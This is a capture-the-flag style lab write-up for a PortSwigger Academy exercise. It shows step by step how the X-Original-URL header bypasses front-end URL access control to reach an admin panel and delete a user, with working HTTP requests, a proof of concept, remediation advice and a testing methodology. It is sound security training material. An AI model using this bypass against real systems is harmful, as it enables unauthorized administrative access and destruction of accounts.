# Lab: URL-Based Access Control Can Be Circumvented

**Difficulty:** Practitioner  
**Category:** Broken Access Control  
**Vulnerability Type:** URL-Based Access Control Bypass  
**Status:** Solved  
**Primary Header:** `X-Original-URL`

---

## 1. Vulnerability Overview

This lab demonstrates how URL-based access control can be bypassed when the front-end system and backend application interpret request URLs differently.

The application contains an administrative panel at:

```http
/admin
```

The front-end system is configured to block external requests to this path. Directly requesting `/admin` returns:

```http
HTTP/1.1 403 Forbidden
Content-Type: application/json; charset=utf-8

"Access denied"
```

However, the backend framework supports the `X-Original-URL` HTTP header. By supplying this header, it is possible to override the URL path used by the backend while keeping the actual request path different.

This creates an inconsistency:

- The front-end checks the actual request path.
- The backend honors the path specified in `X-Original-URL`.

As a result, an attacker can bypass the front-end restriction and access administrative functionality.

**Lab objective:** Access the admin panel and delete the user `carlos`.

---

## 2. Initial Investigation

### Step 1: Access the Admin Panel Directly

The first step was to identify the administrative endpoint.

The application exposed an `/admin` link, so I tested it directly using Burp Repeater.

**Request:**

```http
GET /admin HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<SESSION-COOKIE>
```

**Response:**

```http
HTTP/1.1 403 Forbidden
Content-Type: application/json; charset=utf-8

"Access denied"
```

### Observation

The response confirmed that direct access to `/admin` was blocked.

However, this did not necessarily mean that the backend application itself enforced the restriction.

The restriction could be implemented by an intermediate front-end component, such as a reverse proxy or another routing layer.

This suggested investigating whether the backend could interpret the requested URL differently from the front-end.

### Additional Investigation: Differential Response Testing

During real-world testing, candidate URL override headers can be investigated by comparing a normal response with a response containing a harmless, non-existent path.

**Baseline request:**

```http
GET / HTTP/1.1
Host: <LAB-HOST>
```

**Test request:**

```http
GET / HTTP/1.1
Host: <LAB-HOST>
X-Original-URL: /not-found-123
```

Compare the HTTP status code, response body, content length, and redirect behavior.

For example, if the baseline returns `200 OK` but the modified request returns `404 Not Found`, this suggests that the supplied header may be influencing request routing.

**Important:** A response change is only an indicator, not definitive proof that the backend honored the header. A proxy, middleware, or another routing component may also cause the difference. Further verification is necessary.

This technique can also be applied individually to other candidate headers, such as `X-Rewrite-URL`, without combining multiple headers in the initial test.

*Note: This is an additional general testing technique. This specific differential test was not performed during this lab.*

---

## 3. Identifying the URL Override Mechanism

### Step 2: Test the `X-Original-URL` Header

The lab description explicitly mentioned that the backend framework supports the `X-Original-URL` HTTP header.

I changed the actual request path from `/admin` to `/` and added the override header.

**Request:**

```http
GET / HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<SESSION-COOKIE>
X-Original-URL: /admin
```

**Response:**

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Cache-Control: no-cache
```

The response contained the administrative panel.

### Observation

The HTML response revealed the following entries:

```html
<h1>Users</h1>

<div>
    <span>wiener - </span>
    <a href="/admin/delete?username=wiener">Delete</a>
</div>

<div>
    <span>carlos - </span>
    <a href="/admin/delete?username=carlos">Delete</a>
</div>
```

This confirmed that the bypass worked.

The front-end received `/`, which was allowed, while the backend interpreted the overridden URL as `/admin`.

**Important finding:** The application exposed administrative functionality through a backend URL override that bypassed the front-end URL restriction.

---

## 4. Identifying the Administrative Action

### Step 3: Identify the Delete Endpoint

After accessing the admin panel, I examined the HTML source.

The application provided a delete link for each user.

The relevant endpoint was:

```http
/admin/delete?username=carlos
```

This revealed two important components:

| Component | Purpose |
|---|---|
| `/admin/delete` | Administrative deletion endpoint |
| `username=carlos` | Identifies the account to delete |

The next step was to invoke this endpoint through the same URL override mechanism.

---

## 5. Exploitation and Troubleshooting

### Step 4: Initial Delete Attempt

I first attempted to access the delete endpoint by placing the complete URL inside `X-Original-URL`.

**Request:**

```http
GET / HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<SESSION-COOKIE>
X-Original-URL: /admin/delete?username=carlos
```

**Response:**

```http
HTTP/1.1 400 Bad Request
Content-Type: application/json; charset=utf-8

"Missing parameter 'username'"
```

### Why Did This Fail?

The backend returned a missing-parameter error.

Although the query parameter was included in `X-Original-URL`, the application did not retrieve it successfully in this request.

This was an important observation: overriding the endpoint path did not guarantee that the backend would resolve the query parameter from the overridden URL in the expected way.

Instead of assuming that the header alone was sufficient, I modified the original request target to include the parameter as well.

### Step 5: Successful Delete Request

I added `username=carlos` to the original request URL while retaining the overridden administrative endpoint.

**Successful Request:**

```http
GET /?username=carlos HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<SESSION-COOKIE>
X-Original-URL: /admin/delete
```

**Response:**

```http
HTTP/1.1 302 Found
Location: /admin
X-Frame-Options: SAMEORIGIN
```

The application returned a redirect to `/admin`.

This was consistent with the expected behavior after invoking the delete functionality.

**Important:** In this successful request, the endpoint path was supplied through `X-Original-URL`, while the `username` parameter was supplied through the original request URL.

---

## 6. Understanding the 302 Redirect and Subsequent 403 Response

After receiving the `302 Found` response, I followed the redirect.

The browser generated another request:

```http
GET /admin HTTP/1.1
Host: <LAB-HOST>
X-Original-URL: /admin/delete
Cookie: session=<SESSION-COOKIE>
```

This time, the response was:

```http
HTTP/1.1 403 Forbidden
Content-Type: application/json; charset=utf-8

"Access denied"
```

Initially, this could appear to indicate that the attack had failed.

However, the important distinction is that the redirect generated a **new HTTP request**.

The two requests had different purposes:

**First request — Administrative action**

```http
GET /?username=carlos
X-Original-URL: /admin/delete
```

The actual request path was `/`, so the front-end restriction was bypassed. The application processed the administrative endpoint and returned a redirect.

**Second request — Redirect destination**

```http
GET /admin
```

This time, the actual request path was `/admin`, so the front-end restriction blocked it.

The second request's 403 response did not undo the previous action.

The final confirmation was the PortSwigger Academy lab status changing to:

```text
LAB Solved
```

This confirmed that `carlos` had been successfully deleted.

**Key lesson:** A redirect failure does not necessarily mean that the action performed by the preceding request failed. Always distinguish between the original action request and the subsequent redirect request.

---

## 7. Technical Breakdown

### How `X-Original-URL` Works

`X-Original-URL` is a non-standard HTTP header that some application frameworks and server configurations support for overriding the URL path used during request processing.

For example:

```http
GET / HTTP/1.1
X-Original-URL: /admin
```

The request has two relevant URL representations:

| Layer | URL |
|---|---|
| Actual request path | `/` |
| Backend-overridden path | `/admin` |

When the front-end access control checks only the actual request path, it sees `/` and allows the request.

If the backend then honors `X-Original-URL`, it processes the request using `/admin`.

This inconsistency creates an opportunity to bypass URL-based restrictions.

---

## 8. Proof of Concept (PoC)

### Administrative Panel Access

```http
GET / HTTP/1.1
Host: <LAB-HOST>
X-Original-URL: /admin
```

**Expected result:** Administrative panel content is returned.

### Delete User

```http
GET /?username=carlos HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<SESSION-COOKIE>
X-Original-URL: /admin/delete
```

**Observed result:**

```http
HTTP/1.1 302 Found
Location: /admin
```

**Final verification:** PortSwigger Academy displayed `LAB Solved`.

---

## 9. Impact

Depending on the application's functionality and the backend authorization controls, this vulnerability can allow an attacker to bypass front-end URL restrictions and access sensitive administrative functionality.

Potential consequences include:

- Unauthorized access to administrative panels.
- Deletion or modification of user accounts.
- Unauthorized changes to application configuration.
- Access to administrative operations that should be restricted.
- Potential privilege escalation when sensitive administrative actions are exposed.

In this lab, the demonstrated impact was unauthorized deletion of the user `carlos`.

The actual impact in a real engagement depends on which backend routes are exposed and whether the backend performs independent authorization checks.

---

## 10. Remediation

### 1. Enforce Authorization on the Backend

Sensitive administrative endpoints must enforce authentication and authorization independently of front-end URL filtering.

### 2. Normalize URL Handling

The front-end and backend should interpret request URLs consistently.

### 3. Handle URL Override Headers Securely

Headers such as:

```http
X-Original-URL
X-Rewrite-URL
```

should be stripped or rejected at the trust boundary unless they are explicitly required.

If they are required, they should only be accepted from trusted infrastructure and handled consistently with access control policies.

### 4. Apply Access Control to the Resolved Route

Authorization decisions must be made against the final route that the backend will execute, not merely the original request path.

### 5. Protect Sensitive Actions

Administrative operations such as deleting users should require appropriate server-side authorization and should use secure state-changing request methods and relevant protections.

---

## 11. Real-World Testing Methodology

During an authorized penetration test, this type of issue can be investigated systematically.

1. Identify restricted endpoints such as `/admin`, `/administrator`, `/internal`, and other sensitive routes.
2. Send direct requests and record the normal access-control response.
3. Determine whether the restriction appears to originate from a proxy, gateway, or backend application.
4. Test supported URL override headers, particularly `X-Original-URL`.
5. Compare how the front-end and backend interpret the actual request path.
6. Inspect accessible administrative responses to identify exposed functionality.
7. Test sensitive actions only within the authorized scope, using a test account or non-destructive verification where possible.
8. Record the complete request and response, including redirects and final application state.

Do not assume that receiving `200 OK` proves an authorization bypass. Confirm that the intended restricted resource or action was actually reached.

---

## 12. Key Learning Points

- Front-end URL filtering is not a replacement for backend authorization.
- URL interpretation differences between proxies and backend frameworks can create access-control bypasses.
- `X-Original-URL` can override the URL path in configurations that support it.
- A request to `/` can potentially reach a protected backend route when the override header is honored.
- Differential response testing can help identify whether candidate headers influence request routing.
- Query parameter handling must be tested rather than assumed. In this lab, the parameter had to be included in the original request target as well.
- A `302 Found` response may follow a successfully executed administrative action.
- A subsequent `403 Forbidden` on the redirect request does not necessarily invalidate the preceding action.
- Always verify the final application state when testing authorization vulnerabilities.

---

**Final Result:** Successfully bypassed the front-end URL restriction, accessed the administrative panel, and deleted the user `carlos`.

**Vulnerability:** URL-Based Access Control Bypass via `X-Original-URL`.

**Lab Status:** Solved.
